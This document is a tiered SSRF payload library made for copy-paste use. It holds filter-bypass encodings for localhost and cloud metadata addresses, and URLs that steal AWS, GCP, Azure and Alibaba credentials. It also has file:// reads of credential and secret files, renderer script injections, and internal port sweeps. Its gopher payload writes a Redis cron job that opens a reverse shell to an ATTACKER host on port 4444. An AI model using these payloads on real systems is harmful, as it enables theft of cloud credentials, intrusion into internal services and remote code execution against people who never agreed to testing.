# Master SSRF Payload Library

Copy-paste tiers. Replace placeholders: `OAST` = your Collaborator/interactsh host, `ATTACKER` = your
server/IP, `ROLE` = discovered IAM role. Mint a **unique OAST subdomain per parameter** for attribution.

---

## TIER 1 — BLIND DETECTION CANARIES (fire first, one per param)

```
http://OAST/
https://OAST/
http://OAST/p1
//OAST/
http://OAST:80/
http://OAST:443/
http://OAST:1337/                 # odd port → easier to spot in logs
```
HTML/PDF/SVG renderer body injections (when the sink renders markup):
```
<img src="http://OAST/img">
<iframe src="http://OAST/if"></iframe>
<link rel="stylesheet" href="http://OAST/css">
<script>fetch('http://OAST/js')</script>
<svg><image xlink:href="http://OAST/svg"/></svg>
<object data="http://OAST/obj"></object>
```
> Confirm: hit must arrive from TARGET egress IP + server-side UA. Browser-IP hit = not SSRF.

---

## TIER 2 — LOCALHOST / INTERNAL REACH

```
http://localhost/
http://127.0.0.1/
http://127.0.0.1:80/   :8080/  :6379/  :9200/  :2375/  :8500/  :2379/  :15672/  :5984/
http://0.0.0.0/
http://[::1]/
http://10.0.0.1/   http://172.16.0.1/   http://192.168.0.1/
http://169.254.169.254/                 # cloud metadata (always test)
http://metadata.google.internal/         # GCP
http://100.100.100.200/                   # Alibaba
```

---

## TIER 3 — FILTER BYPASS: 127.0.0.1 ENCODINGS

```
http://127.1/
http://0/
http://2130706433/                 # decimal
http://0x7f000001/                 # hex
http://0177.0.0.1/                 # octal
http://127.0.0.1.nip.io/
http://localtest.me/
http://[::1]/   http://[::]/
http://[0:0:0:0:0:ffff:127.0.0.1]/
```

## TIER 4 — FILTER BYPASS: 169.254.169.254 ENCODINGS (memorize)

```
http://169.254.169.254/
http://2852039166/                       # decimal
http://0xA9FEA9FE/                        # hex
http://0xA9.0xFE.0xA9.0xFE/               # dotted hex
http://0250.0376.0250.0376/               # octal
http://169.254.169.254./                  # trailing dot
http://169.254.169.254.nip.io/
http://[::ffff:a9fe:a9fe]/                # IPv4-mapped IPv6
http://[0:0:0:0:0:ffff:169.254.169.254]/
http://[64:ff9b::a9fe:a9fe]/              # NAT64
http://[64:ff9b::169.254.169.254]/
```

## TIER 5 — FILTER BYPASS: PARSER CONFUSION & REDIRECT

```
http://allowed.com@169.254.169.254/
http://169.254.169.254#@allowed.com/
http://169.254.169.254?@allowed.com/
http://allowed.com\@169.254.169.254/
http://169.254.169.254\.allowed.com/
http://foo@allowed.com@169.254.169.254/
http://allowed.com.169.254.169.254.nip.io/
http://169.254.169.254%2523.allowed.com/
http:169.254.169.254/
//169.254.169.254/
# Whitespace/CRLF in host:
http://169.254.169.254%0d%0a/
http://169.254.169.254%09/
http://169.254.169.254%20/
# Redirect chain (host an endpoint that 302s to internal):
http://ATTACKER/r            # → 302 Location: http://169.254.169.254/latest/meta-data/...
# DNS rebinding (rbndr: 127.0.0.1 ⇄ 169.254.169.254):
http://7f000001.a9fea9fe.rbndr.us/
```

---

## TIER 6 — AWS METADATA (IMDSv1, no header)

```
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE
http://169.254.169.254/latest/dynamic/instance-identity/document
http://169.254.169.254/latest/meta-data/iam/info
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/meta-data/
```
IMDSv2 (needs PUT then header):
```
PUT http://169.254.169.254/latest/api/token        H: X-aws-ec2-metadata-token-ttl-seconds: 21600
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/   H: X-aws-ec2-metadata-token: TOKEN
```

## TIER 7 — GCP / AZURE / OTHER METADATA

```
# GCP (H: Metadata-Flavor: Google)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/project/project-id
http://metadata.google.internal/computeMetadata/v1/instance/attributes/
# GCP header-free legacy:
http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token?alt=json

# Azure (H: Metadata: true)
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/

# DigitalOcean (no header)
http://169.254.169.254/metadata/v1/
# Alibaba (no header)
http://100.100.100.200/latest/meta-data/ram/security-credentials/
# Oracle OCI (H: Authorization: Bearer Oracle)
http://169.254.169.254/opc/v2/instance/
# Kubernetes SA token (via file://)
file:///var/run/secrets/kubernetes.io/serviceaccount/token
```

---

## TIER 8 — PROTOCOL SMUGGLING

```
# file:// (full-read SSRF → LFI)
file:///etc/passwd
file:///proc/self/environ
file:///root/.aws/credentials
file:///app/.env
file:///var/run/secrets/kubernetes.io/serviceaccount/token

# dict:// (fingerprint / simple cmds)
dict://127.0.0.1:6379/INFO
dict://127.0.0.1:11211/stats
dict://127.0.0.1:25/

# gopher:// → Redis cron RCE
gopher://127.0.0.1:6379/_FLUSHALL%0d%0aSET%201%20%22%5Cn%5Cn*%20*%20*%20*%20*%20bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2FATTACKER%2F4444%200%3E%261%5Cn%5Cn%22%0d%0aCONFIG%20SET%20dir%20%2Fvar%2Fspool%2Fcron%2F%0d%0aCONFIG%20SET%20dbfilename%20root%0d%0aSAVE%0d%0a

# gopher:// → forge IMDSv2 PUT (add header SSRF can't)
gopher://169.254.169.254:80/_PUT%20/latest/api/token%20HTTP/1.1%0d%0aHost:169.254.169.254%0d%0aX-aws-ec2-metadata-token-ttl-seconds:21600%0d%0a%0d%0a

# OOB scheme confirmation
gopher://OAST:80/_test
ftp://OAST/
```

---

## TIER 9 — RENDERER FULL-READ (PDF/HTML-to-image embeds the response)

```html
<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">
<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>
<script>fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/').then(r=>r.text()).then(t=>document.body.innerText=t)</script>
<object data="file:///etc/passwd"></object>
<svg><image xlink:href="http://127.0.0.1:8080/admin"/></svg>
```

---

## TIER 10 — PORT/SERVICE SWEEP (semi-blind oracle via status/length/timing)

```
http://127.0.0.1:22/    http://127.0.0.1:25/     http://127.0.0.1:3306/
http://127.0.0.1:5432/  http://127.0.0.1:6379/   http://127.0.0.1:8080/
http://127.0.0.1:9200/  http://127.0.0.1:2375/   http://127.0.0.1:2379/
http://127.0.0.1:8500/  http://127.0.0.1:15672/  http://127.0.0.1:5984/
# App framework introspection (huge secret yield):
http://127.0.0.1:8080/actuator/env
http://127.0.0.1:8080/actuator/health
http://127.0.0.1:8080/debug/pprof/
http://127.0.0.1:8500/v1/kv/?recurse
http://127.0.0.1:2379/v2/keys/?recursive=true
```

---

## QUICK HEADER/PARAM INJECTION TEST SET

```
# Try the canary in each request location:
?url=http://OAST/        ?uri=  ?dest=  ?image_url=  ?callback=  ?webhook=  ?feed=  ?proxy=  ?next=  ?redirect=
JSON body:   {"url":"http://OAST/"}   {"image_url":"http://OAST/"}   {"webhook":"http://OAST/"}
Headers:     X-Forwarded-Host: OAST   |   Referer: http://OAST/   |   Forwarded: host=OAST
SSO/SAML:    metadata_url=http://OAST/   |   jwks_uri / OIDC discovery URL = http://OAST/
```
